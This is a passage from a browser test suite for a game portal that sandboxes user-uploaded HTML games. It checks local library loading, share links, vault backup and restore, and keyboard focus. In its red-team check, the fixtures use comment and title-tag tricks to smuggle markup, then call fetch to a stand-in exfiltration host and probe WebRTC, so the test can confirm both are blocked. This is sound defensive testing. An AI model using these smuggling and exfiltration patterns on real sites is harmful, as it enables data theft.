    assert.strictEqual(frameAttrs.report.formSubmitBlocked, true);
    assert.strictEqual(frameAttrs.report.baseCount, 0);
    assert.strictEqual(frameAttrs.report.refreshMetaCount, 0);
    assert.strictEqual(externalRequests.length, 0);

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 5. Built-in Three.js Demo Cartridge resolves `/vendor/three.module.min.js` inside 'null' origin
  // ---------------------------------------------------------------------------
  await runCheck('Built-in Three.js Demo Cartridge: resolves `import * as THREE from "three"` via /vendor/three.module.min.js & renders WebGL with 0 external requests', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    const vendorResponses = [];
    const pageErrors = [];

    page.on('pageerror', err => pageErrors.push(err.message));
    page.on('request', req => {
      if (isExternalUrl(req.url(), baseUrl)) {
        externalRequests.push(req.url());
      }
    });
    page.on('response', res => {
      if (res.url().includes('/vendor/three.module.min.js')) {
        vendorResponses.push({
          status: res.status(),
          acao: res.headers()['access-control-allow-origin'] || ''
        });
      }
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__threeReady = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'NEXORA_CARTRIDGE_THREE_READY') {
          window.__threeReady = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/cartridge/demo-skyline-cube-runner-3d`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame');
    await page.waitForFunction(() => window.__threeReady !== null, null, { timeout: 10000 });

    const threeState = await page.evaluate(() => ({
      ready: window.__threeReady,
      flagshipsCount: document.querySelectorAll('#cartridge-flagships-grid .game-card').length
    }));

    assert.ok(vendorResponses.length >= 1);
    assert.strictEqual(vendorResponses[0].status, 200);
    assert.strictEqual(vendorResponses[0].acao, '*');
    assert.ok(threeState.ready && threeState.ready.revision);
    assert.strictEqual(threeState.ready.renderer, 'webgl');
    assert.ok(threeState.ready.width > 0 && threeState.ready.height > 0);
    assert.ok(threeState.flagshipsCount >= 4);
    assert.strictEqual(pageErrors.length, 0, `Uncaught page errors: ${JSON.stringify(pageErrors)}`);
    assert.strictEqual(externalRequests.length, 0);

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 5b. CDN links to common game libraries load NexoraPlay's own copies inside the sandbox
  // ---------------------------------------------------------------------------
  await runCheck('CDN game libraries: Phaser, p5, Matter, Howler, three.js and OrbitControls links load local copies with 0 external requests', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    const pageErrors = [];
    page.on('pageerror', err => pageErrors.push(err.message));
    page.on('request', req => {
      if (isExternalUrl(req.url(), baseUrl)) externalRequests.push(req.url());
    });
    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__libReports = {};
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'LIB_PROBE') window.__libReports[e.data.payload.kind] = e.data.payload;
      });
    });
    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#header-byog-btn');

    const classicHtml = `<!DOCTYPE html><html><head><title>Classic Libs</title>
<script src="https://cdn.jsdelivr.net/npm/phaser@3.60.0/dist/phaser.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/matter-js/0.19.0/matter.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/howler@2.2.3/dist/howler.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/p5@1.9.0/lib/p5.min.js"></script>
</head><body><script>
window.parent.postMessage({ type: 'LIB_PROBE', payload: { kind: 'classic',
  phaser: typeof Phaser !== 'undefined' && String(Phaser.VERSION || ''),
  matter: typeof Matter !== 'undefined' && typeof Matter.Engine.create === 'function',
  howler: typeof Howl === 'function',
  p5: typeof p5 === 'function' } }, '*');
</script></body></html>`;
    const moduleHtml = `<!DOCTYPE html><html><head><title>Module Libs</title></head><body><script type="module">
import * as THREE from 'https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js';
import { OrbitControls } from 'https://unpkg.com/three@0.160.0/examples/jsm/controls/OrbitControls.js';
window.parent.postMessage({ type: 'LIB_PROBE', payload: { kind: 'module',
  revision: THREE.REVISION, orbit: typeof OrbitControls === 'function' } }, '*');
</script></body></html>`;

    await page.evaluate(async ({ classicHtml, moduleHtml }) => {
      const { saveCartridge } = await import('/portal/cartridge/cartridgeVault.js');
      await saveCartridge({ id: 'lib-probe-classic', title: 'Classic Libs', html: classicHtml });
      await saveCartridge({ id: 'lib-probe-module', title: 'Module Libs', html: moduleHtml });
    }, { classicHtml, moduleHtml });

    await page.goto(`${baseUrl}/cartridge/lib-probe-classic`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__libReports && window.__libReports.classic, null, { timeout: 15000 });
    // Each page.goto reloads the portal and the init script resets __libReports, so keep each report.
    const classicReport = await page.evaluate(() => window.__libReports.classic);
    await page.goto(`${baseUrl}/cartridge/lib-probe-module`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__libReports && window.__libReports.module, null, { timeout: 15000 });
    const reports = { classic: classicReport, module: await page.evaluate(() => window.__libReports.module) };

    assert.ok(/^3\./.test(reports.classic.phaser), `Phaser loaded: ${reports.classic.phaser}`);
    assert.strictEqual(reports.classic.matter, true);
    assert.strictEqual(reports.classic.howler, true);
    assert.strictEqual(reports.classic.p5, true);
    assert.ok(Number(reports.module.revision) >= 160, `three.js loaded: ${reports.module.revision}`);
    assert.strictEqual(reports.module.orbit, true);
    assert.strictEqual(externalRequests.length, 0, `External requests: ${externalRequests.join(', ')}`);
    assert.strictEqual(pageErrors.length, 0, `Uncaught page errors: ${JSON.stringify(pageErrors)}`);
    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 6. Tier 1 `#cart=` URL Share Round-Trip, `.nxvault` Export/Restore, Gold Key & Modal FocusTrap
  // ---------------------------------------------------------------------------
  await runCheck('Tier 1 #cart= < 1800-char URL share round-trip, .nxvault export/restore, Gold Key & CartridgeStudioModal FocusTrap + Escape restore', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__sharedCartReady = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'SHARED_CART_BOOTED') {
          window.__sharedCartReady = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#header-byog-btn');

    await page.focus('#header-byog-btn');
    await page.keyboard.press('Enter');
    await page.waitForSelector('#cartridge-studio-modal:not(.hidden)', { timeout: 5000 });

    const modalOpened = await page.evaluate(() => {
      const m = document.getElementById('cartridge-studio-modal');
      const opener = document.getElementById('header-byog-btn');
      return {
        role: m?.getAttribute('role'),
        ariaModal: m?.getAttribute('aria-modal'),
        openerExpanded: opener?.getAttribute('aria-expanded'),
        focusInsideModal: Boolean(m && m.contains(document.activeElement))
      };
    });
    assert.strictEqual(modalOpened.role, 'dialog');
    assert.strictEqual(modalOpened.ariaModal, 'true');
    assert.strictEqual(modalOpened.openerExpanded, 'true');
    assert.strictEqual(modalOpened.focusInsideModal, true);

    await page.keyboard.press('Shift+Tab');
    const stillInsideAfterShiftTab = await page.evaluate(() => {
      const m = document.getElementById('cartridge-studio-modal');
      return Boolean(m && m.contains(document.activeElement));
    });
    assert.strictEqual(stillInsideAfterShiftTab, true);

    // The key box shows only where a key can be had
    assert.strictEqual(await page.locator('#byog-gold-key-input').count(), 0, 'no supporter box while no key is on sale');
    await page.evaluate(async () => {
      const { MONETIZATION_CONFIG } = await import('/portal/config/monetization.config.js');
      MONETIZATION_CONFIG.supporter.checkoutUrl = 'https://example.com/key';
      window.dispatchEvent(new CustomEvent('nexora:cartridges_updated'));
    });
    await page.waitForSelector('#byog-gold-key-input', { timeout: 4000 });
    await page.fill('#byog-gold-key-input', VALID_GOLD_SUPPORTER_KEY);
    await page.click('#byog-gold-key-btn');
    await page.waitForFunction(() => document.body.classList.contains('gold-cabinet-unlocked'), null, { timeout: 4000 });

    await page.keyboard.press('Escape');
    const afterEscape = await page.evaluate(() => ({
      hidden: document.getElementById('cartridge-studio-modal')?.classList.contains('hidden'),
      openerExpanded: document.getElementById('header-byog-btn')?.getAttribute('aria-expanded'),
      activeId: document.activeElement?.id
    }));
    assert.strictEqual(afterEscape.hidden, true);
    assert.strictEqual(afterEscape.openerExpanded, 'false');
    assert.strictEqual(afterEscape.activeId, 'header-byog-btn');

    const vaultRoundTrip = await page.evaluate(async () => {
      const vault = await import('/portal/cartridge/cartridgeVault.js');
      await vault.clearVault();
      await vault.saveCartridge({
        id: 'vault-game-a',
        title: 'Star Hopper',
        author: 'Alice',
        html: '<!DOCTYPE html><html><head><title>Star Hopper</title></head><body><canvas></canvas></body></html>'
      });
      await vault.saveCartridge({
        id: 'vault-game-b',
        title: 'Drift Maze',
        author: 'Bob',
        html: '<!DOCTYPE html><html><head><title>Drift Maze</title></head><body><canvas></canvas></body></html>'
      });
      const exported = await vault.exportVaultBackup();
      await vault.clearVault();
      const emptyCount = (await vault.listCartridges()).length;
      const restoreRes = await vault.restoreVaultBackup(exported);
      const restored = await vault.listCartridges();

      // The same file twice is one game; a full vault gives up only a game that is also published
      const html = (n) => `<!DOCTYPE html><html><head><title>Draft ${n}</title></head><body><canvas></canvas></body></html>`;
      const once = await vault.saveCartridge({ title: 'Draft 0', html: html(0) });
      const twice = await vault.saveCartridge({ title: 'Draft 0', html: html(0) });
      for (let n = 1; (await vault.listCartridges()).length < vault.MAX_VAULT_CARTRIDGES; n += 1) await vault.saveCartridge({ title: `Draft ${n}`, html: html(n) });
      const refused = await vault.saveCartridge({ title: 'One too many', html: html('extra') }).then(() => '', (e) => e.message);
      await vault.markCartridgePublished(once.id, 'abc123');
      await vault.saveCartridge({ title: 'One too many', html: html('extra') });
      const full = await vault.listCartridges();
      await vault.clearVault();

      // A backup brings back which games are published, and the newest first
      await vault.saveCartridge({ id: 'older-one', title: 'Older', html: html('older') });
      await vault.markCartridgePublished('older-one', 'abcdefghij');
      await new Promise((r) => setTimeout(r, 5));
      await vault.saveCartridge({ id: 'newer-one', title: 'Newer', tool: 'claude', html: html('newer') });
      const backup = await vault.exportVaultBackup();
      await vault.clearVault();
      await vault.restoreVaultBackup(backup);
      const back = (await vault.listCartridges()).map((c) => [c.title, c.publishedId, c.tool].join('|')).join(' ');

      // A full disk: the change is taken in and then thrown out. The game stays playable until the tab closes
      const put = IDBObjectStore.prototype.put;
      IDBObjectStore.prototype.put = function (...given) { const asked = put.apply(this, given); this.transaction.abort(); return asked; };
      await vault.saveCartridge({ id: 'no-room', title: 'No Room', html: html('no room') });
      IDBObjectStore.prototype.put = put;
      const noRoom = [(await vault.getCartridge('no-room'))?.title, vault.goesWithTheTab('no-room'), vault.goesWithTheTab('newer-one'), (await vault.listCartridges()).length].join('|');
      await vault.updateCartridgeThumbnail('no-room', 'data:image/png;base64,AAAA');
      // The connection is taken away without a word, as an iPhone does with a tab that slept
      const ask = IDBDatabase.prototype.transaction;
      let line = null;
      IDBDatabase.prototype.transaction = function (...given) { line = this; return ask.apply(this, given); };
      await vault.listCartridges();
      IDBDatabase.prototype.transaction = ask;
      line.close();
      const afterSleep = (await vault.listCartridges()).length;
      const roomAgain = [vault.goesWithTheTab('no-room'), (await vault.listCartridges()).length].join('|');
      await vault.clearVault();
      return {
        sameId: once.id === twice.id,
        back,
        afterSleep,
        noRoom,
        roomAgain,
        refused,
        madeRoom: full.length === vault.MAX_VAULT_CARTRIDGES && !full.some((c) => c.id === once.id) && full.some((c) => c.id === 'vault-game-a'),
        emptyCount,
        restoredCount: restoreRes.restoredCount,
        titles: restored.map(c => c.title).sort()
      };
    });
    assert.strictEqual(vaultRoundTrip.sameId, true, 'the same file dropped twice stays one saved game');
    assert.strictEqual(vaultRoundTrip.back, 'Newer||claude Older|abcdefghij|', 'a backup keeps what is published, by which tool, and the order');
    assert.strictEqual(vaultRoundTrip.afterSleep, 3, 'a lost connection is made again');
    assert.strictEqual(vaultRoundTrip.noRoom, 'No Room|true|false|3', 'a game the disk has no room for is still found');
    assert.strictEqual(vaultRoundTrip.roomAgain, 'false|3', 'and is written down as soon as there is room');
    assert.match(vaultRoundTrip.refused, /100/, 'a full vault of drafts says so and throws nothing out');
    assert.strictEqual(vaultRoundTrip.madeRoom, true, 'only the published copy makes room');
    assert.strictEqual(vaultRoundTrip.emptyCount, 0);
    assert.strictEqual(vaultRoundTrip.restoredCount, 2);
    assert.deepStrictEqual(vaultRoundTrip.titles, ['Drift Maze', 'Star Hopper']);

    const tinyGameHtml = `<!DOCTYPE html><html><head><title>Pocket Spark</title></head><body><canvas id="g" width="240" height="120"></canvas><script>window.parent.postMessage({type:'SHARED_CART_BOOTED',payload:{title:document.title,origin:String(window.origin)}},'*');</script></body></html>`;
    const encoded = await encodeCartridgeHash(tinyGameHtml, { title: 'Pocket Spark', author: 'ShareTester' });
    assert.ok(encoded.length < 1800);

    await page.goto(`${baseUrl}/${encoded.hash}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame', { timeout: 6000 });
    await page.waitForFunction(() => window.__sharedCartReady !== null, null, { timeout: 6000 });

    const sharedState = await page.evaluate(() => ({
      pathname: window.location.pathname,
      heading: document.querySelector('.player-game-title')?.textContent?.trim(),
      booted: window.__sharedCartReady
    }));
    assert.strictEqual(sharedState.pathname, '/cartridge/shared');
    assert.strictEqual(sharedState.heading, 'Pocket Spark');
    assert.strictEqual(sharedState.booted.origin, 'null');

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 7. Red-Team CSP Smuggling & Virtual Touch Pad Single-Keystroke Invariants
  // ---------------------------------------------------------------------------
  await runCheck('Red-Team Air-Gap: blocks <!-- <head> -->, <title><head></title>, RTCPeerConnection, and Touch Pad fires 1 keydown (not 2)', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    await page.route('**/*', (route) => {
      const reqUrl = route.request().url();
      if (isExternalUrl(reqUrl, baseUrl)) {
        externalRequests.push(reqUrl);
        return route.abort();
      }
      return route.continue();
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__redReports = [];
      window.__keyPresses = [];
      window.addEventListener('message', (e) => {
        if (e.data?.type === 'RED_TEAM_REPORT') window.__redReports.push(e.data.payload);
        if (e.data?.type === 'KEY_SINGLE_TEST') window.__keyPresses.push(e.data.payload);
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });

    const commentBypassHtml = `<!DOCTYPE html><!-- <head> --><html><head><title>Comment Smuggle</title></head><body><canvas width="100" height="100"></canvas><script>(async()=>{let blocked=false;try{await fetch('https://evil-exfil.example/steal');}catch(_){blocked=true;}const hasRtc=['RTCPeerConnection','webkitRTCPeerConnection','mozRTCPeerConnection'].some((n)=>window[n]&&/native code/.test(Function.prototype.toString.call(window[n])))||(await new window.RTCPeerConnection().createOffer()).sdp!=='';window.parent.postMessage({type:'RED_TEAM_REPORT',payload:{case:'comment',blocked,hasRtc}},'*');})();</script></body></html>`;
    const titleBypassHtml = `<!DOCTYPE html><html><title><head></title><head></head><body><canvas width="100" height="100"></canvas><script>(async()=>{let blocked=false;try{await fetch('https://evil-exfil.example/steal2');}catch(_){blocked=true;}window.parent.postMessage({type:'RED_TEAM_REPORT',payload:{case:'title',blocked}},'*');})();</script></body></html>`;
    const touchSingleHtml = `<!DOCTYPE html><html><head><title>Touch Single</title></head><body><canvas width="200" height="100"></canvas><script>let c=0;window.addEventListener('keydown',e=>{c++;window.parent.postMessage({type:'KEY_SINGLE_TEST',payload:{c,key:e.key}},'*');});</script></body></html>`;

    await page.evaluate(async ([h1, h2, h3]) => {
      const vault = await import('/portal/cartridge/cartridgeVault.js');
      await vault.saveCartridge({ id: 'rt-comment', title: 'RT Comment', html: h1 });
      await vault.saveCartridge({ id: 'rt-title', title: 'RT Title', html: h2 });
      await vault.saveCartridge({ id: 'rt-touch', title: 'RT Touch', html: h3 });
    }, [commentBypassHtml, titleBypassHtml, touchSingleHtml]);

    await page.goto(`${baseUrl}/cartridge/rt-comment`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__redReports.length >= 1, null, { timeout: 6000 });
    const commentReport = await page.evaluate(() => window.__redReports[0]);

    await page.goto(`${baseUrl}/cartridge/rt-title`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__redReports.length >= 1, null, { timeout: 6000 });
    const titleReport = await page.evaluate(() => window.__redReports[0]);

    assert.strictEqual(commentReport.blocked, true);
    assert.strictEqual(commentReport.hasRtc, false);
    assert.strictEqual(titleReport.blocked, true);
    assert.strictEqual(externalRequests.length, 0);

    await page.goto(`${baseUrl}/cartridge/rt-touch`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#cartridge-touch-btn');
    await page.waitForTimeout(300);
    await page.click('#cartridge-touch-btn');
    await page.locator('#cartridge-touch-overlay [data-code="ArrowRight"]').dispatchEvent('pointerdown');
    await page.waitForTimeout(200);
    const keyPresses = await page.evaluate(() => window.__keyPresses);
    assert.strictEqual(keyPresses.length, 1);

    await context.close();
  });

  console.log(`\n===================================================================`);
  console.log(`🎉 SPRINT 6 BYOG CARTRIDGE DECK VERIFICATION PASSED (${passed} / ${passed} checks)`);
  console.log(`===================================================================`);
} finally {
  if (browser) await browser.close().catch(() => {});
  if (server) await server.close().catch(() => {});
}
